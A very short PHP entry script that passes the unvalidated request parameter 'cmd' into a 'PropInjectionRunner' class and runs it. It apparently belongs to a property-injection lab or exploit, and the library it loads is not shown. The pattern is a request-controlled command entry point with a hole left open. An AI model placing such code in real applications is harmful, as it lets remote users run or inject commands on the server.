<?php
// Constructs the runner from prop_injection_lib.php with request data.
$runner = new PropInjectionRunner($_GET['cmd']);
$runner->go();
